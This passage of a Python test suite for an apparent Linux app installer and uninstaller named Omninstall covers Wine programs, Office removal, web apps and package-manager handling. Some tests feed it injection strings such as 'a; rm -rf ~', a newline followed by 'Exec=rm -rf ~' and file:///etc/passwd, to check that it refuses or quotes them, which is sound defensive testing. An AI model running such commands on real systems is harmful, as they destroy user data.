        self.assertEqual(uninstaller.win_command(progs["Inno_is1"]["quiet"]), ["C:\\Program Files\\Inno\\unins000.exe", "/SILENT"])
        self.assertEqual(uninstaller.win_command('"/bin/sh" -c "rm -rf ~"'), [])   # registry text never becomes a Linux command
        self.assertEqual((progs["7-Zip"]["version"], progs["7-Zip"]["bytes"]), ("23.01", 0x1400 * 1024))
        self.assertEqual(progs["{AAAA-1}"]["name"], 'Café "Pro"')
        self.assertEqual(uninstaller.program_key("7-Zip 23.01 (x64)"), "7zip")
        (prefix / "user.reg").write_text(f'WINE REGISTRY Version 2\n{k}Discord] 1\n"DisplayName"="Discord"\n"DisplayVersion"="1.0.9"\n')   # installed «only for me»
        self.assertEqual({p["name"] for p in uninstaller.wine_programs(prefix)}, {"7-Zip 23.01 (x64)", 'Café "Pro"', "Old 32-bit", "Inno Setup", "Discord"})
        (prefix / "drive_c/Program Files/7-Zip").mkdir(parents=True)
        (prefix / "drive_c/Program Files/Common Files").mkdir()
        inv = uninstaller.inventory(fresh=True)
        seven = next(x for x in inv["pc"] if x["kind"] == "wine" and x["name"].startswith("7-Zip"))
        v = uninstaller.preview(seven["id"])
        self.assertEqual([x["path"] for x in v["leftovers"]], [str(prefix / "drive_c/Program Files/7-Zip")])
        self.assertIn("uninstaller --remove 7-Zip", v["commands"][0])
        (prefix / "drive_c/Program Files/Inno Setup 6").mkdir()
        self.mk(".local/share/applications/wine/Programs/Inno Setup 6/Inno Setup FAQ.desktop")
        inno = next(x for x in inv["pc"] if x["kind"] == "wine" and x["name"] == "Inno Setup")
        left = {x["path"] for x in uninstaller.preview(inno["id"])["leftovers"]}
        self.assertIn(str(prefix / "drive_c/Program Files/Inno Setup 6"), left)                        # «Inno Setup 6» = «Inno Setup»
        self.assertIn(str(self.menu / "wine/Programs/Inno Setup 6"), left)                              # Wine's menu folder for it
        self.assertEqual(uninstaller.program_key("Inno Setup versión 6.7.3"), "innosetup")              # the name Wine shows in Spanish
        self.assertTrue(uninstaller.preview(inno["id"])["commands"][0].endswith("unins000.exe' /SILENT"))   # without questions

    def test_cada_app_web_es_una(self):
        """Every web app of Chrome was one single app: removing one took all, and a browser of your own folder was offered with it."""
        chrome = self.mk("Apps/chrome/google-chrome", b"\x7fELF")
        for n, name in (("chrome-aaaa-Default", "Gmail"), ("chrome-bbbb-Default", "Drive")):
            self.entry(n, Name=name, Exec=f"{chrome} --profile-directory=Default --app-id={n[7:11]}")
            self.entry("opt-" + n, Name=name + " de /opt", Exec=f"/opt/google/chrome/google-chrome --app-id={n[7:11]}")
        self.entry("WebApp-Notas12", Name="Notas", Exec=f'{chrome} --app="https://notas.example" --user-data-dir=x')
        self.entry("electron", Name="Electron", Exec=f"{chrome} --app={self.home}/Apps/chrome/app.asar")   # not a web app
        self.entry("webapp-..", Name="Trampa", Exec=f'{chrome} --app="https://x.example"')
        for d in ("profiles/Notas12", "firefox/Otra", "profiles/Otra"):
            self.mk(f".local/share/ice/{d}/Cookies")
        self.mk(".var/app/org.mozilla.firefox/data/ice/firefox/Notas12/cookies")
        web = {x["name"]: x for x in uninstaller.inventory(fresh=True)["pc"] if x["kind"] == "web"}
        self.assertEqual(set(web), {"Gmail", "Drive", "Gmail de /opt", "Drive de /opt", "Notas", "Trampa"})
        see = lambda n: uninstaller.preview(web[n]["id"])
        self.assertEqual((see("Gmail")["main"], see("Gmail")["leftovers"]), ([str(self.menu / "chrome-aaaa-Default.desktop")], []))
        self.assertEqual({x["path"] for x in see("Notas")["leftovers"]},
                         {str(self.home / ".local/share/ice/profiles/Notas12"), str(self.home / ".var/app/org.mozilla.firefox/data/ice/firefox/Notas12")})
        self.assertEqual(see("Trampa")["leftovers"], [])

    def test_inventario_vista_previa_y_desinstalar(self):
        app = self.mk("Apps/Cool-2.1.AppImage", b"\x7fELF")
        self.entry("cool", Name="Cool", **{"Name[es]": "Genial", "Comment": "A cool app", "Exec": f'"{app}" %U', "X-AppImage-Version": "2.1"})
        self.entry("hidden", Name="Hidden", NoDisplay="true", Exec="hidden")
        self.entry("omninstall", Name="Omninstall", Exec="omninstall")
        self.mk(".config/cool/settings.ini")
        inv = uninstaller.inventory(fresh=True)
        names = [x["name"] for x in inv["pc"]]
        self.assertNotIn("Hidden", names)
        self.assertNotIn("Omninstall", names)                     # Omninstall does not offer to remove itself
        cool = next(x for x in inv["pc"] if x["kind"] == "appimage")
        self.assertEqual(cool["version"], "2.1")
        self.assertEqual(cool["description"]["en"], "A cool app")
        for x in inv["pc"] + inv["omninstall"]:                   # every app has a name, a version and a description
            self.assertTrue(x["name"] and core.tr(x["version"]) and core.tr(x["description"]), x)
        v = uninstaller.preview(cool["id"])
        self.assertEqual(set(v["main"]), {str(self.menu / "cool.desktop"), str(app)})
        keys = [x["key"] for x in v["leftovers"] if x["path"].endswith(".config/cool")]
        self.assertEqual(len(keys), 1)
        name, steps = uninstaller.run(v["token"], keys + ["999", "/etc", "../../x"])
        ctx = Ctx()
        for s in steps:
            self.assertIsNone(s.argv)                        # nothing here needs a command or a password
            self.assertIsNone(s.root)
            s.fn(ctx)
        trash = self.home / ".local/share/Trash/files"
        self.assertEqual(sorted(p.name for p in trash.iterdir()), ["Cool-2.1.AppImage", "cool", "cool.desktop"])
        with self.assertRaises(core.OmninstallError):             # a preview is used once
            uninstaller.run(v["token"], [])

    def test_lo_que_el_sistema_necesita_no_se_quita(self):
        for n in ("cinnamon", "systemd", "linux-image-6.8.0-1-generic", "mint-meta-cinnamon", "sudo", "python3", "gdm3"):
            self.assertTrue(uninstaller.PROTECTED.match(n), n)
        for n in ("vlc", "gimp", "python3-requests", "brave-browser"):
            self.assertFalse(uninstaller.PROTECTED.match(n), n)
        uninstaller.find = lambda iid: uninstaller.item("pc", iid, "Archivos", "pkg", "6", None, keys=["nemo"], pkg="nemo")
        uninstaller.simulate = lambda pkgs, orphans=False: (["nemo", "cinnamon"], True)
        uninstaller.pkg_info = lambda pkgs: {}
        v = uninstaller.preview("pkg:nemo")
        self.assertIn("cinnamon", v["blocked"]["es"])
        with self.assertRaises(core.OmninstallError):
            uninstaller.run(v["token"], [], confirmed=True)
        uninstaller.simulate = lambda pkgs, orphans=False: (["vlc", "vlc-plugin-x"], True)
        v = uninstaller.preview("pkg:vlc")
        self.assertTrue(v["confirm"])
        with self.assertRaises(core.OmninstallError):             # several packages: only with confirmation
            uninstaller.run(v["token"], [])

    # --- the Office this PC already had (P46): it is on the list with its name, and it goes only from its own card and with a yes
    def old_office(self):
        """An Office like the one of the office365-linux project, all of it inside the tests' folder."""
        base = TMP / "oldoffice"
        shutil.rmtree(base, ignore_errors=True)
        self.addCleanup(shutil.rmtree, base, True)
        cx, menus, icons = base / "opt/winecx", base / "applications", base / "hicolor"
        for d in (cx / "bin", cx / "launchers", menus, icons / "256x256/apps"):
            d.mkdir(parents=True)
        for n, name in (("word", "Microsoft Word 365"), ("excel", "Microsoft Excel 365")):
            sh = cx / f"launchers/{n}365.sh"
            sh.write_text("#!/bin/sh\n")
            sh.chmod(0o755)
            (menus / f"{n}365.desktop").write_text(f"[Desktop Entry]\nType=Application\nName={name}\nExec={sh} %F\nIcon={n}365\n")
            (icons / f"256x256/apps/{n}365.svg").write_text("<svg/>")
        self.mk(".Microsoft_Office_365/drive_c/Program Files/Microsoft Office/root/Office16/WINWORD.EXE")
        self.mk(".Microsoft_Office_365/drive_c/users/yo/Desktop/carta.docx")
        for k, v in (("WINECX", cx), ("HICOLOR", icons), ("SYSTEM_MENUS", [menus]), ("SYSTEM_ENTRY", re.compile(re.escape(str(menus)) + r"/[^/]+\.desktop")),
                     ("owners", lambda paths: {str(p): "winecx" for p in paths if str(p) == str(cx)}), ("pkg_info", lambda pkgs: {}),
                     ("simulate", lambda pkgs, orphans=False: ([*pkgs, *(["libfaudio0"] if orphans else [])], True))):
            p = unittest.mock.patch.object(uninstaller, k, v)
            p.start()
            self.addCleanup(p.stop)
        set_registry({})
        self.addCleanup(set_registry, {})
        uninstaller.forget()
        return cx, menus, icons, self.home / ".Microsoft_Office_365"

    def test_el_office_que_ya_estaba_sale_y_se_puede_quitar(self):
        cx, menus, icons, folder = self.old_office()
        one = [x for x in uninstaller.inventory(True)["pc"] if x.get("office")]
        self.assertEqual([(x["name"], x["kept"], len(x["programs"])) for x in one], [("Microsoft 365 (Office)", True, 2)])   # «office» finds it
        self.assertIn("Office", one[0]["source"]["es"])
        self.assertEqual(uninstaller.mark([{"name": "Microsoft 365 (Office)", "refs": ["special:office"]}])[0]["have"], one[0]["id"])   # and the store gives it its tick
        v = uninstaller.preview(one[0]["id"])
        self.assertEqual((v["blocked"], v["confirm"], v["removes"], v["extra"]), (None, True, ["winecx"], ["libfaudio0"]))
        self.assertIn("Papelera", v["warn"]["es"])
        self.assertTrue(v["goes"][1].startswith(str(folder) + " ("))
        files = [str(menus / "excel365.desktop"), str(menus / "word365.desktop"), str(icons / "256x256/apps/excel365.svg"), str(icons / "256x256/apps/word365.svg")]
        self.assertEqual([v["goes"][0], *v["goes"][2:]], ["winecx", str(cx), *files])      # all that will go is said before
        with self.assertRaises(core.OmninstallError):                                      # never without a yes
            uninstaller.run(v["token"], [])
        set_registry({"win.office-adopted": {"id": "win.office-adopted", "name": "Microsoft 365", "kind": "adopted", "prefix": str(folder), "wine": str(cx / "bin/wine")}})
        v = uninstaller.preview(one[0]["id"])
        with unittest.mock.patch.object(uninstaller.pm(), "t", {**(uninstaller.pm().t or {}), "remove": ["quita"]}), unittest.mock.patch.object(uninstaller.pm(), "name", "otro"):
            name, steps = uninstaller.run(v["token"], [], confirmed=True)
        self.assertEqual(steps[1].root, [["quita", "winecx"], ["rm", "-rf", "--one-file-system", "--", str(cx)], ["rm", "-f", "--", *files]])
        # Word on screen: nothing is closed nor removed
        word = subprocess.Popen([r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "-c", "import time; time.sleep(60)"], executable=sys.executable,
                                env={**os.environ, "WINEPREFIX": str(folder)})
        try:
            end = time.time() + 10
            while not uninstaller.office_open(folder) and time.time() < end:
                time.sleep(.05)
            with self.assertRaises(core.OmninstallError) as said:
                steps[0].fn(Ctx())
            self.assertIn("ciérralo", said.exception.text["es"])
        finally:
            word.kill()
            word.wait()
        # closed, but its server stays on: it is told to end
        (cx / "bin/wineserver").write_text(f'#!/bin/sh\necho "$1 $WINEPREFIX" > {shlex.quote(str(cx / "asked"))}\n')
        (cx / "bin/wineserver").chmod(0o755)
        with unittest.mock.patch.object(jail, "in_use", side_effect=lambda p: not (cx / "asked").exists()):
            steps[0].fn(Ctx())
        self.assertEqual((cx / "asked").read_text().strip(), f"-k {folder}")
        ctx = Ctx()
        for s in steps[2:]:
            s.fn(ctx)
        self.assertFalse(folder.exists())
        self.assertTrue((self.home / ".local/share/Trash/files/.Microsoft_Office_365/drive_c/users/yo/Desktop/carta.docx").exists())   # it can come back
        self.assertEqual(core.Registry.all(), {})                       # nor in «My apps»
        self.assertIn("Papelera", ctx.result["message"]["es"])

    def test_el_office_que_ya_estaba_no_se_va_con_otra_cosa(self):
        cx, menus, _icons, folder = self.old_office()
        # another Windows program that borrows its Wine: an app of its own, and then the Wine stays
        (menus / "otro.desktop").write_text(f"[Desktop Entry]\nType=Application\nName=Otro\nExec=env WINEPREFIX={self.home}/.otro {cx}/launchers/word365.sh\n")
        inv = uninstaller.inventory(True)["pc"]
        self.assertEqual(sorted((x["name"], bool(x.get("office"))) for x in inv), [("Microsoft 365 (Office)", True), ("Otro", False)])
        office = next(x for x in inv if x.get("office"))
        v = uninstaller.preview(office["id"])
        self.assertEqual((v["removes"], str(cx) in v["goes"]), ([], False))
        self.assertIn("Otro", v["warn"]["es"])
        self.assertNotIn(str(cx), str(uninstaller.PREVIEWS[v["token"]]["left"]))
        self.assertFalse(any("winecx" in str(c[:4]) for s in uninstaller.uninstall_steps(office, []) for c in s.root or []))
        # and that other program only loses its menu entry: nothing is said about Office
        v = uninstaller.preview(next(x["id"] for x in inv if x["name"] == "Otro"))
        self.assertEqual((v["warn"], v["confirm"], v["goes"]), (None, True, [str(menus / "otro.desktop")]))
        # a package that would take its Wine along: refused
        with unittest.mock.patch.object(uninstaller, "find", lambda iid: uninstaller.item("pc", iid, "Foo", "pkg", "1", None, keys=["foo"], pkg="foo")), \
                unittest.mock.patch.object(uninstaller, "simulate", lambda pkgs, orphans=False: (["foo", "winecx"], True)):
            v = uninstaller.preview("pkg:foo")
            self.assertEqual(v["blocked"], uninstaller.KEPT)
            with self.assertRaises(core.OmninstallError):
                uninstaller.run(v["token"], [], confirmed=True)
        # its folder goes to the Trash only when asked for by its name, and nothing inside it nor around it even so
        for p, asked in ((folder, False), (folder / "drive_c", True)):
            with self.assertRaises(core.OmninstallError):
                uninstaller.trash(p, asked=asked)
        self.assertTrue((folder / "drive_c").is_dir())

    def test_office_instalado_con_omninstall_tambien_dice_office(self):
        self.old_office()
        set_registry({"win.microsoft-365": {"id": "win.microsoft-365", "name": "Microsoft 365", "kind": "office", "prefix": str(self.home / "w"), "wine": "/x/wine"}})
        inv = uninstaller.inventory(True)
        self.assertEqual([x["name"] for x in inv["omninstall"]], ["Microsoft 365 (Office)"])
        self.assertEqual(uninstaller.mark([{"name": "Microsoft 365 (Office)", "refs": []}])[0]["have"], "omninstall:win.microsoft-365")

    def test_registro_guarda_version_y_descripcion(self):
        job = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=lambda c: (core.Registry.put("t.win", name="Win", kind="windows"),
                                                                                    core.Registry.put("t.flat", name="Engine", kind="flatpak", ref="a.b.C")))])
        job.meta = {"version": "9.1", "description": core.T("Hace cosas", "Does things")}
        self.assertTrue(job.execute())
        reg = core.Registry.all()
        self.assertEqual((reg["t.win"]["version"], reg["t.win"]["description"]["es"]), ("9.1", "Hace cosas"))
        self.assertNotIn("description", reg["t.flat"])       # a helper it brought along does not take its description
        core.Registry.drop("t.win")
        core.Registry.drop("t.flat")

    def test_marca_lo_instalado(self):
        inv = {"omninstall": [], "pc": [{"id": "menu:k", "name": "Krita", "kind": "menu"}, {"id": "flatpak:org.gimp.GIMP", "name": "Otro", "kind": "flatpak", "ref": "org.gimp.GIMP"}]}
        with unittest.mock.patch.object(uninstaller, "inventory", lambda: inv), unittest.mock.patch.object(uninstaller, "installed_packages", lambda: {"vlc"}):
            res = uninstaller.mark([{"name": "VLC", "refs": ["native:vlc"]}, {"name": "GIMP", "refs": ["flatpak:org.gimp.GIMP"]},
                                    {"name": "Krita", "refs": ["flatpak:org.kde.krita"]}, {"name": "Nuevo", "refs": ["native:nuevo"]}])
        self.assertEqual([r["have"] for r in res], ["pkg:vlc", "flatpak:org.gimp.GIMP", "menu:k", None])

    def test_nadie_espera_a_la_lista_de_instaladas(self):
        """With a slow disk the list of installed apps takes 20 s: the home page, the store and «My apps» were blank meanwhile."""
        set_registry({})
        go = threading.Event()
        self.addCleanup(go.set)
        real = uninstaller.flatpaks

        def slow():
            go.wait(60)
            return real()
        with unittest.mock.patch.object(uninstaller, "flatpaks", slow), unittest.mock.patch.dict(uninstaller._cache, {"at": 0.0, "data": None}):
            start = time.monotonic()
            picks = server.api_picks(None, {})
            self.assertGreater(len(picks["results"]), 30)
            self.assertFalse(picks["ready"])
            self.assertFalse(server.view_subject(server.subject("refs", refs=["special:office"], name="x"))["ready"])
            self.assertTrue(server.api_apps(None, {})["ready"])   # none installed with Omninstall: nothing to wait for
            self.assertLess(time.monotonic() - start, 30)   # whoever waited for the list would take 60
            go.set()
            self.assertTrue(server.api_picks(None, {"wait": "1"})["ready"])
            self.assertTrue(server.api_picks(None, {})["ready"])


# --------------------------------------------------------------------------- core
class TestNucleo(unittest.TestCase):
    def test_slug(self):
        self.assertEqual(core.slug("../.."), "app")
        self.assertNotIn("/", core.slug("a/b\\c"))
        self.assertEqual(core.slug(""), "app")

    def test_exec_quote(self):
        self.assertEqual(core.exec_quote("/usr/bin/vlc"), "/usr/bin/vlc")
        self.assertEqual(core.exec_quote("/a b/c"), '"/a b/c"')
        self.assertIn(core.exec_quote("100%"), ("100%%", '"100%%"'))
        self.assertEqual(core.exec_quote('$(x)"'), '"\\\\$(x)\\\\""')
        self.assertNotIn("\n", core.exec_quote("a\nExec=rm -rf ~"))   # a new line would add a key to the .desktop file
        self.assertNotIn("\0", core.exec_quote("\0"))

    def test_las_pruebas_no_piden_la_contrasena(self):
        for k in ("pkexec", "sudo", "doas"):
            self.assertEqual(core.which(k), str(TMP / "nobody" / k))
            self.assertEqual(subprocess.run([k, "true"], capture_output=True).returncode, 126)

    def test_root_instala_solo_lo_que_se_miro(self):
        """Between looking at the card and typing the password, another program could change the file: root notices."""
        d = Path(tempfile.mkdtemp(dir=TMP))
        a, b = d / "a; b $(x).deb", d / "a (1).deb"
        a.write_text("uno")
        b.write_text("dos")
        cmd = core.checked(["sh", "-c", 'cat "$@"; dirname "$1"', "sh"], [(str(a), core.sha256(a)), (str(b), None)])
        r = subprocess.run(["sh", "-c", shlex.join(cmd)], capture_output=True, text=True)
        self.assertEqual((r.returncode, r.stdout[:6]), (0, "unodos"), r.stderr)
        self.assertRegex(r.stdout, r"/var/tmp/omninstall\.\w+")
        self.assertFalse(os.path.exists(r.stdout[6:].strip()))       # its copy goes away
        a.write_text("otro")
        r = subprocess.run(cmd, capture_output=True, text=True)
        self.assertEqual((r.returncode, r.stdout), (1, ""))
        self.assertIn("ha cambiado", r.stderr)
        self.assertEqual(list(Path("/var/tmp").glob("omninstall.*")), [])

    def test_as_root_cita(self):
        argv = core.as_root([["apt-get", "install", "-y", "a; rm -rf ~"]])
        script = argv[-1]
        self.assertIn("'a; rm -rf ~'", script)
        self.assertEqual(argv[-3:-1], ["/bin/sh", "-c"])

    def test_registro_y_borrado_seguro(self):
        ctx = Ctx()
        mine = core.APPS / "prueba"
        mine.mkdir(parents=True)
        outside = TMP / "no-es-de-omninstall.txt"
        outside.write_text("guardado")
        core.Registry.put("prueba", name="Prueba", kind="portable", paths=[str(mine), str(outside)])
        self.assertIn("prueba", core.Registry.all())
        core.remove_paths(ctx, core.Registry.all()["prueba"]["paths"])
        core.Registry.drop("prueba")
        self.assertFalse(mine.exists())
        self.assertTrue(outside.exists(), "Omninstall must never delete what it did not create")
        self.assertNotIn("prueba", core.Registry.all())

    def test_las_pruebas_no_tocan_tu_carpeta(self):
        for p in (Path.home(), core.HOME, Path(jail.HOME), uninstaller.HOME, core.SHARE, core.CACHES, core.DATA, core.CACHE, core.MENU, core.BIN):
            self.assertIn(TMP, p.parents)

    def test_ours(self):
        self.assertFalse(core.ours(Path.home() / ".bashrc"))
        self.assertFalse(core.ours("/usr/bin/python3"))
        self.assertFalse(core.ours(core.MENU / "firefox.desktop"))
        self.assertTrue(core.ours(core.MENU / "omninstall-x.desktop"))

    def test_acceso_del_menu(self):
        f = core.desktop_entry("t1", "Prueba\nExec=malo", ["/opt/a b/run", "--x=$HOME"], None, "c")
        text = Path(f).read_text().split("[Desktop Action")[0]
        self.assertEqual(text.count("\nExec="), 1)
        self.assertIn('Exec="/opt/a b/run" "--x=\\\\$HOME"', text)

    def test_trabajo_que_falla(self):
        def boom(ctx):
            raise core.OmninstallError("falló", "failed")
        j = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=boom)])
        self.assertFalse(j.execute())
        self.assertEqual(j.state, "failed")
        self.assertEqual(j.error, {"es": "falló", "en": "failed"})

    def test_trabajo_con_bug(self):
        j = core.Job(core.T("x", "x"), [core.Step(core.T("a", "a"), fn=lambda ctx: 1 / 0)])
        self.assertFalse(j.execute())
        self.assertIn("ZeroDivisionError", j.error["en"])

    def test_descarga_solo_https(self):
        with self.assertRaises(core.OmninstallError):
            core.fetch("http://example.com/")
        with self.assertRaises(core.OmninstallError):
            core.fetch("file:///etc/passwd")
        for bad in ("https://a..b.example/x", "https://" + "a" * 70 + ".example/x", "https://[::1"):   # an address that cannot be is said, not «unexpected error»
            with self.assertRaises(core.OmninstallError):
                core.fetch(bad)
            job = core.Job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: core.download(ctx, bad, TMP / "x"))])
            self.assertFalse(core.work(job))
            self.assertNotIn("inesperado", job.error["es"])

    def test_abrir_con_uri(self):
        cli = load_cli()
        f = TMP / "Mi instalador ñ.deb"
        f.write_bytes(b"x")
        self.assertEqual(cli.local_path("file://" + str(f).replace(" ", "%20").replace("ñ", "%C3%B1")), f)
        self.assertEqual(cli.local_path(str(f)), f)
        core.DOWNLOADS.mkdir(parents=True, exist_ok=True)
        (core.DOWNLOADS / "setup.exe").write_bytes(b"MZ")
        self.assertEqual(cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: None)]), 0)
        self.assertFalse(core.DOWNLOADS.exists())    # the CLI also empties the downloads (81 MB of CCleaner stayed)
        seen = []   # without a terminal to type into, «sudo» cannot ask: the password window does
        cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: seen.append(ctx.terminal))])
        self.assertEqual(seen, [sys.stdin.isatty()])
        shown = io.StringIO()   # …and the steps and errors are still printed (they went silent without a terminal)
        with contextlib.redirect_stdout(shown):
            cli.run_job(core.T("x", "x"), [core.Step(core.T("x", "x"), fn=lambda ctx: ctx.log("hola desde el paso"))])
        self.assertIn("hola desde el paso", shown.getvalue())

    def test_sistema(self):
        i = system.info()
        self.assertIn(i["arch"], ("x86_64", "aarch64", "armv7l", "i686", "riscv64"))
        self.assertTrue(system.VALID.match("libreoffice-writer"))
        self.assertFalse(system.VALID.match("a;b"))
        self.assertFalse(system.VALID.match("-rf"))


# --------------------------------------------------------------------------- store and links
YAML = """PackageIdentifier: Notepad++.Notepad++
PackageVersion: 8.7
InstallerType: nullsoft
Installers:
- Architecture: x86
  InstallerUrl: https://example.com/npp.x86.exe
  InstallerSha256: AAAA
- Architecture: x64
  InstallerUrl: https://example.com/npp.x64.exe
  InstallerSha256: BBBB
- Architecture: arm64
  InstallerUrl: http://example.com/npp.arm64.exe
  InstallerSha256: CCCC
ManifestType: installer
"""


class TestTienda(unittest.TestCase):
    def test_acceso_directo_con_nulo(self):
        info = struct.pack("<IIIII", 0, 0x1C, 1, 0, 0x1C) + b"\0" * 8 + b"C:\\App\\a.exe\0"
        info = struct.pack("<I", len(info)) + info[4:]
        lnk = b"L\0\0\0" + b"\0" * 16 + struct.pack("<I", 2 | 32 | 128) + b"\0" * 52 + info + struct.pack("<H", 1) + "\0".encode("utf-16-le")
        f = TMP / "CCleaner.lnk"
        f.write_bytes(lnk)
        self.assertEqual(formats.lnk_target(f), ("C:\\App\\a.exe", ""))   # CCleaner counts the final NUL in its arguments

    def test_acceso_directo_con_comillas(self):
        """Discord, Slack and every app of that kind: «Update.exe --processStart "My App.exe"». Cut at the spaces, it opened nothing."""
        import windows
        cut = windows.win_args
        self.assertEqual(cut('--processStart "My App.exe" /x'), ["--processStart", "My App.exe", "/x"])
        self.assertEqual(cut('--dir="C:\\Program Files\\A" "" -b'), ["--dir=C:\\Program Files\\A", "", "-b"])
        self.assertEqual((cut(""), cut("  "), cut('/LOG="a b')), ([], [], ["/LOG=a b"]))

        def link(target, args):
            info = struct.pack("<IIIII", 0, 0x1C, 1, 0, 0x1C) + b"\0" * 8 + target.encode() + b"\0"
            info = struct.pack("<I", len(info)) + info[4:]
            return b"L\0\0\0" + b"\0" * 16 + struct.pack("<I", 2 | 32 | 128) + b"\0" * 52 + info + struct.pack("<H", len(args)) + args.encode("utf-16-le")
        d = Path(tempfile.mkdtemp(dir=TMP))
        self.addCleanup(shutil.rmtree, d, True)
        menu = d / "drive_c/ProgramData/Microsoft/Windows/Start Menu/Programs"
        menu.mkdir(parents=True)
        (d / "drive_c/App").mkdir()
        make_pe(d / "drive_c/App/Update.exe")
        (menu / "My App.lnk").write_bytes(link("C:\\App\\Update.exe", '--processStart "My App.exe"'))
        saved = core.Registry.all()
        self.addCleanup(set_registry, saved)
        set_registry({"win.my-app": {"name": "My App", "kind": "windows", "portable": True, "prefix": str(d), "wine": "/x/wine", "paths": []}})
        windows.adopt()
        self.assertEqual(core.Registry.all()["win.my-app"]["launch"][-3:], ["--processStart", "My App.exe", "--"])

    def test_buscar_en_tu_idioma(self):
        """The window in French showed the descriptions in French, and searching for what they say found nothing."""
        saved, core.CURRENT.lang = getattr(core.CURRENT, "lang", None), "fr"
        try:
            word = max(re.findall(r"\w+", core.tr(next(p for p in store.picks() if p["name"] == "Firefox")["summary"])), key=len)
            found = store.search(word, sources=["none"])["results"]
        finally:
            core.CURRENT.lang = saved
        self.assertIn("Firefox", [r["name"] for r in found])
        self.assertFalse([p["name"] for p in store.picks() if re.search(r"(?i)completo|entero", p["name"])])   # the name is the same in every language

    def test_manifiesto_con_una_lista_delante(self):
        got = store.winget_pick(store.yaml_installers("""InstallerType: exe
NestedInstallerFiles:
- RelativeFilePath: a.exe
InstallerSwitches:
  Silent: /S /D="C:\\My App"
Installers:
- Architecture: x64
  InstallerUrl: https://example.com/a.exe
  InstallerSha256: AAAA
ManifestType: installer
"""))
        self.assertEqual(store.windows.win_args(got["InstallerSwitches.Silent"]), ["/S", "/D=C:\\My App"])

    def test_descripcion_de_winget(self):
        saved, job = store.fetch, core.Job(core.T("x", "x"), [])
        store.fetch = lambda url, **k: b"PackageName: CCleaner\nPublisher: Piriform Software Ltd\nShortDescription: >\n  Clean your PC\x07\n  and more.\nDescription: >\n  Long\nTags:\n- cleaner\n"
        core.CURRENT.job = job
        try:
            store.winget_about("https://example.invalid/a.locale.en-US.yaml")
        finally:
            store.fetch, core.CURRENT.job = saved, None
        self.assertEqual(job.meta["publisher"], "Piriform Software Ltd")
        self.assertEqual(job.meta["description"]["es"], "Clean your PC  and more.")   # the real manifest uses a «>» block

    def test_busqueda_pone_primero_lo_de_omninstall(self):
        saved = dict(store.SOURCES)
        store.SOURCES.clear()
        store.SOURCES["winget"] = lambda q: [{"name": n, "summary": core.T("x", "x"), "refs": ["winget:" + n], "source": "winget"} for n in ("OfficeCLI", "Office Runner")]
        try:
            names = [r["name"] for r in store.search("office")["results"]]
            store.SOURCES["winget"] = lambda q: [{"name": "Mirror for Photoshop Server", "summary": core.T("x", "x"), "refs": ["winget:x"], "source": "winget"}]
            photoshop = [r["name"] for r in store.search("photoshop")["results"]]
        finally:
            store.SOURCES.clear()
            store.SOURCES.update(saved)
        self.assertEqual(names[0], "Microsoft 365 (Office)")   # it was 18th of 60, behind «Office Runner»
        self.assertEqual(photoshop[0], "Adobe Creative Cloud")   # the one that installs it, not whatever carries its name

    def test_yaml_winget(self):
        items = store.yaml_installers(YAML)
        self.assertEqual(len(items), 3)
        self.assertEqual(items[1]["InstallerType"], "nullsoft")
        if system.ARCH == "x86_64":
            self.assertEqual(store.winget_pick(items)["InstallerSha256"], "BBBB")

    def test_puntuacion_de_archivos(self):
        s = links.score_asset
        self.assertIsNone(s("app.AppImage.sha256"))
        self.assertIsNone(s("checksums.txt"))
        self.assertIsNone(s("nvim-wasm-emscripten.zip"))
        self.assertEqual(s("Setup-1.0.exe")[1], "windows")
        self.assertEqual(s("app-1.0.apk")[1], "android")
        self.assertEqual(s("app.dmg")[1], "apple")
        if system.ARCH == "x86_64":
            self.assertGreater(s("App-x86_64.AppImage")[0], s("app-linux-x86_64.tar.gz")[0])
            self.assertIsNone(s("app-linux-arm64.tar.gz"))

    def test_enlaces_sin_red(self):
        name, routes = links.resolve("ppa:obsproject/obs-studio")
        self.assertEqual(routes[0].id, "ppa")
        name, routes = links.resolve("https://play.google.com/store/apps/details?id=org.telegram.messenger")
        self.assertEqual(name, "org.telegram.messenger")
        self.assertIsNone(links.resolve("vlc"))
        self.assertEqual(links.resolve(" HTTPS://bueno.example/a.deb")[0], "a.deb")   # as some keyboards write it
        with self.assertRaises(core.OmninstallError):
            links.resolve("http://example.com/app.deb")

    def test_ppa_con_inyeccion(self):
        r = links.resolve("ppa:a/b;rm -rf ~")
        self.assertTrue(r is None or all("rm -rf" not in json.dumps(x.view()) for x in r[1]))

    @unittest.skipUnless(NET, "OMNINSTALL_NET=1")
    def test_busqueda_real(self):
        r = store.search("vlc")
        self.assertEqual(r["results"][0]["name"], "VLC")

    @unittest.skipUnless(NET, "OMNINSTALL_NET=1")
    def test_github_real(self):
        name, routes = links.resolve("BurntSushi/ripgrep")
        self.assertTrue(any(x.id.startswith("asset") for x in routes))

# --------------------------------------------------------------------------- every distro, simulated
# What each distro says (os-release), which tools it has, and what those tools answer. Omninstall must pick the
# right manager, understand the answers and build the right commands. Nothing real is run.
DISTROS = {
    "Linux Mint": ({"ID": "linuxmint", "ID_LIKE": "ubuntu debian"}, {"apt-get", "dpkg", "apt-cache"}, "apt"),
    "Debian": ({"ID": "debian"}, {"apt-get", "dpkg"}, "apt"),
    "Pop!_OS": ({"ID": "pop", "ID_LIKE": "ubuntu debian"}, {"apt-get", "dpkg"}, "apt"),
    "Fedora": ({"ID": "fedora"}, {"dnf", "rpm"}, "dnf"),
    "Rocky": ({"ID": "rocky", "ID_LIKE": "rhel centos fedora"}, {"dnf", "rpm"}, "dnf"),
    "openSUSE": ({"ID": "opensuse-tumbleweed", "ID_LIKE": "opensuse suse"}, {"zypper", "rpm"}, "zypper"),
    "Arch": ({"ID": "arch"}, {"pacman"}, "pacman"),
    "Manjaro": ({"ID": "manjaro", "ID_LIKE": "arch"}, {"pacman"}, "pacman"),
    "Fedora+apt": ({"ID": "fedora"}, {"dnf", "rpm", "apt-get"}, "dnf"),
    "Alpine": ({"ID": "alpine"}, {"apk"}, "apk"),
    "Void": ({"ID": "void"}, {"xbps-install", "xbps-query"}, "xbps"),
    "Solus": ({"ID": "solus"}, {"eopkg"}, "eopkg"),
